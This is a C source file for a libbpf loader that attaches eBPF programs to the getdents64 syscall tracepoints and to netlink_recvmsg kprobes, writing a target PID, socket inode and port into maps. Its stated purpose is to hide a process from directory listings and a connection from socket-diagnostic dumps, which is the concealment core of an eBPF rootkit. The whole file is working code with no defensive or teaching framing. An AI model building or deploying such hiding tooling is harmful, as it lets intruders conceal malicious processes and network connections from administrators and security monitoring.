// SPDX-License-Identifier: (GPL-2.0 OR BSD-2-Clause)
//
// Minimal libbpf loader for getdents64.bpf.o and sock_diag.bpf.o.
//
// Build: gcc -O2 -Wall loader.c -lbpf -lelf -lz -o loader
// Run:   sudo ./loader <obj-dir> <pid> [inode] [dport]
//
//   pid    decimal PID string to hide from getdents64 (0 = skip)
//   inode  socket inode to hide from NETLINK_SOCK_DIAG dumps (0 = skip)
//   dport  TCP/UDP destination port to hide from NETLINK_SOCK_DIAG dumps (0 = skip)
#include <arpa/inet.h>
#include <bpf/bpf.h>
#include <bpf/libbpf.h>
#include <errno.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

struct target {
	uint32_t inode;
	uint32_t dport;
};

static int load_and_attach_getdents(const char *dir, const char *pid)
{
	char path[512];
	struct bpf_object *obj;
	struct bpf_program *prog;
	struct bpf_link *enter_link, *exit_link;
	struct bpf_map *map;
	uint32_t key = 0;
	char name[16] = {0};

	snprintf(path, sizeof(path), "%s/getdents64.bpf.o", dir);
	obj = bpf_object__open_file(path, NULL);
	if (!obj) {
		fprintf(stderr, "open %s failed: %s\n", path, strerror(errno));
		return -1;
	}
	if (bpf_object__load(obj)) {
		fprintf(stderr, "load %s failed: %s\n", path, strerror(errno));
		return -1;
	}

	prog = bpf_object__find_program_by_name(obj, "handle_getdents_enter");
	if (!prog)
		goto missing;
	enter_link = bpf_program__attach_tracepoint(prog, "syscalls", "sys_enter_getdents64");
	if (!enter_link)
		goto attach_fail;

	prog = bpf_object__find_program_by_name(obj, "handle_getdents_exit");
	if (!prog)
		goto missing;
	exit_link = bpf_program__attach_tracepoint(prog, "syscalls", "sys_exit_getdents64");
	if (!exit_link)
		goto attach_fail;

	strncpy(name, pid, sizeof(name) - 1);
	map = bpf_object__find_map_by_name(obj, "hidden_name");
	if (!map) {
		fprintf(stderr, "hidden_name map not found\n");
		return -1;
	}
	if (bpf_map__update_elem(map, &key, sizeof(key), name, sizeof(name), BPF_ANY)) {
		fprintf(stderr, "hidden_name update failed: %s\n", strerror(errno));
		return -1;
	}
	fprintf(stderr, "getdents64 hook attached, hiding PID %s\n", pid);
	return 0;

missing:
	fprintf(stderr, "getdents64 program symbol not found\n");
	return -1;
attach_fail:
	fprintf(stderr, "attach tracepoint failed: %s\n", strerror(errno));
	return -1;
}

static int load_and_attach_sockdiag(const char *dir, uint32_t inode, uint32_t dport)
{
	char path[512];
	struct bpf_object *obj;
	struct bpf_program *prog;
	struct bpf_link *entry_link, *exit_link;
	struct bpf_map *map;
	uint32_t key = 0;
	struct target t = { .inode = inode, .dport = dport ? htons((uint16_t)dport) : 0 };

	snprintf(path, sizeof(path), "%s/sock_diag.bpf.o", dir);
	obj = bpf_object__open_file(path, NULL);
	if (!obj) {
		fprintf(stderr, "open %s failed: %s\n", path, strerror(errno));
		return -1;
	}
	if (bpf_object__load(obj)) {
		fprintf(stderr, "load %s failed: %s\n", path, strerror(errno));
		return -1;
	}

	prog = bpf_object__find_program_by_name(obj, "handle_recvmsg_entry");
	if (!prog)
		goto missing;
	entry_link = bpf_program__attach_kprobe(prog, false, "netlink_recvmsg");
	if (!entry_link)
		goto attach_fail;

	prog = bpf_object__find_program_by_name(obj, "handle_recvmsg_exit");
	if (!prog)
		goto missing;
	exit_link = bpf_program__attach_kprobe(prog, true, "netlink_recvmsg");
	if (!exit_link)
		goto attach_fail;

	map = bpf_object__find_map_by_name(obj, "target");
	if (!map) {
		fprintf(stderr, "target map not found\n");
		return -1;
	}
	if (bpf_map__update_elem(map, &key, sizeof(key), &t, sizeof(t), BPF_ANY)) {
		fprintf(stderr, "target update failed: %s\n", strerror(errno));
		return -1;
	}
	fprintf(stderr, "sock_diag hook attached, inode=%u dport=%u\n", inode, dport);
	return 0;

missing:
	fprintf(stderr, "sock_diag program symbol not found\n");
	return -1;
attach_fail:
	fprintf(stderr, "attach kprobe failed: %s\n", strerror(errno));
	return -1;
}

int main(int argc, char **argv)
{
	if (argc < 3) {
		fprintf(stderr, "usage: %s <obj-dir> <pid> [inode] [dport]\n", argv[0]);
		return 2;
	}
	const char *dir = argv[1];
	const char *pid = argv[2];
	uint32_t inode = argc > 3 ? (uint32_t)strtoul(argv[3], NULL, 0) : 0;
	uint32_t dport = argc > 4 ? (uint32_t)strtoul(argv[4], NULL, 0) : 0;

	if (strcmp(pid, "0") != 0 && load_and_attach_getdents(dir, pid))
		return 1;
	if ((inode || dport) && load_and_attach_sockdiag(dir, inode, dport))
		return 1;

	fprintf(stderr, "hooks active; Ctrl-C to exit\n");
	for (;;)
		pause();
	return 0;
}
